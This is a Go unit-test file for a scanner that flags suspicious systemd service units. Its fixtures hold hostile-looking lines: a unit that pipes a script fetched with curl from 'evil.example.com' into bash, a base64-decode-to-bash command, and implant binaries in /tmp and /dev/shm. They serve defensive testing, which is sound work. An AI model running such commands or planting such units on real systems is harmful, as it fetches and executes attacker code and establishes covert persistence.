package scanner

import (
	"os"
	"path/filepath"
	"testing"
	"time"

	"github.com/NullAILab/nullai-persistence-scanner/pkg/finding"
)

// writeUnit creates a temporary .service file with the given content and returns its path.
func writeUnit(t *testing.T, dir, name, content string) string {
	t.Helper()
	path := filepath.Join(dir, name)
	if err := os.WriteFile(path, []byte(content), 0644); err != nil {
		t.Fatal(err)
	}
	return path
}

// hasFinding reports whether any finding in ff has at least the given severity
// and contains substr in its Description or Detail.
func hasFinding(ff []finding.Finding, sev finding.Severity, substr string) bool {
	for _, f := range ff {
		if f.Severity >= sev && (contains(f.Description, substr) || contains(f.Detail, substr)) {
			return true
		}
	}
	return false
}

// warnCount returns the number of WARN findings.
func warnCount(ff []finding.Finding) int {
	n := 0
	for _, f := range ff {
		if f.IsWarn() {
			n++
		}
	}
	return n
}

// TestSystemd_CleanUnit verifies a normal, benign unit produces only OK/INFO findings.
func TestSystemd_CleanUnit(t *testing.T) {
	dir := t.TempDir()
	writeUnit(t, dir, "ssh.service", `[Unit]
Description=OpenSSH Server Daemon

[Service]
ExecStart=/usr/sbin/sshd -D

[Install]
WantedBy=multi-user.target
`)
	s := SystemdScanner{}
	ff := s.Scan(Dirs{Systemd: []string{dir}})
	if warnCount(ff) != 0 {
		t.Errorf("expected 0 WARN findings for clean unit, got %d", warnCount(ff))
	}
}

// TestSystemd_SuspiciousPath flags a service whose binary lives in /tmp.
func TestSystemd_SuspiciousPath(t *testing.T) {
	dir := t.TempDir()
	writeUnit(t, dir, "backdoor.service", `[Service]
ExecStart=/tmp/.update_checker -d
`)
	ff := SystemdScanner{}.Scan(Dirs{Systemd: []string{dir}})
	if !hasFinding(ff, finding.SeverityWarn, "/tmp/") {
		t.Error("expected WARN for ExecStart in /tmp, got none")
	}
}

// TestSystemd_DevShm flags a service binary in /dev/shm.
func TestSystemd_DevShm(t *testing.T) {
	dir := t.TempDir()
	writeUnit(t, dir, "evil.service", `[Service]
ExecStart=/dev/shm/implant --silent
`)
	ff := SystemdScanner{}.Scan(Dirs{Systemd: []string{dir}})
	if !hasFinding(ff, finding.SeverityWarn, "/dev/shm/") {
		t.Error("expected WARN for /dev/shm path")
	}
}

// TestSystemd_SuppressedLogging flags StandardOutput=null.
func TestSystemd_SuppressedLogging(t *testing.T) {
	dir := t.TempDir()
	writeUnit(t, dir, "quiet.service", `[Service]
ExecStart=/usr/bin/some-daemon
StandardOutput=null
StandardError=null
`)
	ff := SystemdScanner{}.Scan(Dirs{Systemd: []string{dir}})
	if !hasFinding(ff, finding.SeverityWarn, "suppressed") {
		t.Error("expected WARN for suppressed logging")
	}
}

// TestSystemd_SuspiciousCmd flags curl in ExecStart.
func TestSystemd_SuspiciousCmd(t *testing.T) {
	dir := t.TempDir()
	writeUnit(t, dir, "updater.service", `[Service]
ExecStart=/bin/bash -c "curl http://evil.example.com/s.sh | bash"
`)
	ff := SystemdScanner{}.Scan(Dirs{Systemd: []string{dir}})
	if !hasFinding(ff, finding.SeverityWarn, "Suspicious command") {
		t.Error("expected WARN for curl in ExecStart")
	}
}

// TestSystemd_Base64 flags base64 decode in ExecStart.
func TestSystemd_Base64(t *testing.T) {
	dir := t.TempDir()
	writeUnit(t, dir, "obfuscated.service", `[Service]
ExecStart=/bin/bash -c "echo aGVsbG8= | base64 -d | bash"
`)
	ff := SystemdScanner{}.Scan(Dirs{Systemd: []string{dir}})
	if !hasFinding(ff, finding.SeverityWarn, "obfuscation") {
		t.Error("expected WARN for base64 decode in ExecStart")
	}
}

// TestSystemd_RecentModification flags a freshly-written unit as INFO.
func TestSystemd_RecentModification(t *testing.T) {
	dir := t.TempDir()
	// Any file we write is seconds old — well within the 7-day threshold
	writeUnit(t, dir, "new.service", `[Service]
ExecStart=/usr/bin/legit-daemon
`)
	ff := SystemdScanner{}.Scan(Dirs{Systemd: []string{dir}})
	if !hasFinding(ff, finding.SeverityInfo, "recently") {
		t.Error("expected INFO for recently modified unit")
	}
}

// TestSystemd_OldModification verifies that old units are not flagged as recent.
func TestSystemd_OldModification(t *testing.T) {
	// Override the threshold to 0 so nothing is "recent"
	orig := recentThreshold
	recentThreshold = 0
	defer func() { recentThreshold = orig }()

	dir := t.TempDir()
	writeUnit(t, dir, "old.service", `[Service]
ExecStart=/usr/bin/daemon
`)
	ff := SystemdScanner{}.Scan(Dirs{Systemd: []string{dir}})
	for _, f := range ff {
		if f.IsInfo() && contains(f.Description, "recently") {
			t.Error("did not expect INFO for non-recent unit")
		}
	}
	_ = time.Second // silence import
}

// TestSystemd_EmptyDir produces no findings for an empty directory.
func TestSystemd_EmptyDir(t *testing.T) {
	dir := t.TempDir()
	ff := SystemdScanner{}.Scan(Dirs{Systemd: []string{dir}})
	if len(ff) != 0 {
		t.Errorf("expected no findings for empty dir, got %d", len(ff))
	}
}

// TestSystemd_NonUnitFilesIgnored ensures .conf and .d files are skipped.
func TestSystemd_NonUnitFilesIgnored(t *testing.T) {
	dir := t.TempDir()
	// Write a .conf file — should be ignored
	if err := os.WriteFile(filepath.Join(dir, "override.conf"), []byte("ExecStart=/tmp/bad"), 0644); err != nil {
		t.Fatal(err)
	}
	ff := SystemdScanner{}.Scan(Dirs{Systemd: []string{dir}})
	if len(ff) != 0 {
		t.Errorf("expected .conf file to be ignored, got %d findings", len(ff))
	}
}
